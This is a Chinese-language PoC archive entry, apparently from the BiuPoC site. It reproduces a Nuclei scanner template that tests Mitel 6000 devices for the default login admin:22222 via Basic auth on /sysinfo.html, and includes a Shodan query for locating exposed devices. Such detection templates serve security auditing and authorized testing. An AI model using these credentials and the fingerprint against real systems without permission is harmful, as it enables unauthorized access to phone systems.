---
title: 'mitel-6000-default-login: Mitel 6000 - Default Login'
cve: ''
severity: 高危
type: ''
vendor: mitel
product: Mitel 6000
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mitel/mitel-6000-default-login.yaml
biupoc_url: https://poc.biu.life/ti/DLSXmG6sBWAQmMei6hzaZe0n1i49LzwOv0IINSGHgbVZAuKQ2dSvIddrl9uACtFoF3fNnGUwRendO_PvkkcgoLg
references:
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mitel/mitel-6000-default-login.yaml
- https://s4e.io/tools/mitel-6000-default-login-misconfiguration-scanner
- https://modemly.com/login-to-MITEL
- https://www.mitel.com/sites/default/files/s3_imports/Business%20Phone%20Systems/MiVoice%205000/Technical%20Documentation/8.0/EN/31_Mitel%206700%20and%206800%20SIP%20Phones%20MiVoice%206900%20IP%20Phones%20-%20%20Installing%20and%20Managing.pdf
- https://support.ringcentral.com/article-v2/Setting-up-and-using-your-Mitel-6900-Series-phone-with-RingCentral.html
- https://open-sez.me/default-passwords-mitel.html
- https://productdocuments.mitel.com/AEM/Business-Phone-Systems/MX-ONE/Device_Documentation_For_MX-ONE/PDF/MX-ONE-Device-Documentation.pdf
---

# mitel-6000-default-login: Mitel 6000 - Default Login

> 数据来源：[BiuPoC](https://poc.biu.life/ti/DLSXmG6sBWAQmMei6hzaZe0n1i49LzwOv0IINSGHgbVZAuKQ2dSvIddrl9uACtFoF3fNnGUwRendO_PvkkcgoLg) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Mitel 6000
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

This template detects the use of default credentials (admin:22222) on Mitel 6000 devices, which may allow unauthorized access to system information.

## PoC

```yaml
id: mitel-6000-default-login

info:
  name: Mitel 6000 - Default Login
  author: matejsmycka
  severity: high
  description: |
   This template detects the use of default credentials (admin:22222) on Mitel 6000 devices, which may allow unauthorized access to system information.
  reference:
    - https://wiki.bicomsystems.com/UADs/Mitel_6930
  metadata:
    verified: true
    max-request: 1
    shodan-query: "Server: Aragorn Mitel"
  tags: mitel,mitel-6000,default-login,vuln

variables:
  username: "admin"
  password: "22222"

http:
  - raw:
      - |
        GET /sysinfo.html HTTP/1.1
        Host: {{Hostname}}
        Authorization: Basic {{base64('{{username}}:{{password}}')}}

    matchers:
      - type: dsl
        dsl:
          - 'status_code == 200'
          - 'contains_all(body, "Mitel", "System Information", "logout.html")'
        condition: and

    extractors:
      - type: dsl
        dsl:
          - '"Username: " + username + " Password: " + password'
# digest: 4a0a00473045022100bc2ad325efc19ac7746f71494d8e22f96d0f991d77f98ebfa378db97e10564710220196ae9d613af7d15be2b7e42a9a9d29bf4c439fb94c3fb8d7a03584991fd1f44:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_mitel-6000-default-login-mitel-6000-default-login.yaml`](../../pocs/2025/2025_mitel-6000-default-login-mitel-6000-default-login.yaml)


## 参考链接

- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/default-logins/mitel/mitel-6000-default-login.yaml
- https://s4e.io/tools/mitel-6000-default-login-misconfiguration-scanner
- https://modemly.com/login-to-MITEL
- https://www.mitel.com/sites/default/files/s3_imports/Business%20Phone%20Systems/MiVoice%205000/Technical%20Documentation/8.0/EN/31_Mitel%206700%20and%206800%20SIP%20Phones%20MiVoice%206900%20IP%20Phones%20-%20%20Installing%20and%20Managing.pdf
- https://support.ringcentral.com/article-v2/Setting-up-and-using-your-Mitel-6900-Series-phone-with-RingCentral.html
- https://open-sez.me/default-passwords-mitel.html
- https://productdocuments.mitel.com/AEM/Business-Phone-Systems/MX-ONE/Device_Documentation_For_MX-ONE/PDF/MX-ONE-Device-Documentation.pdf
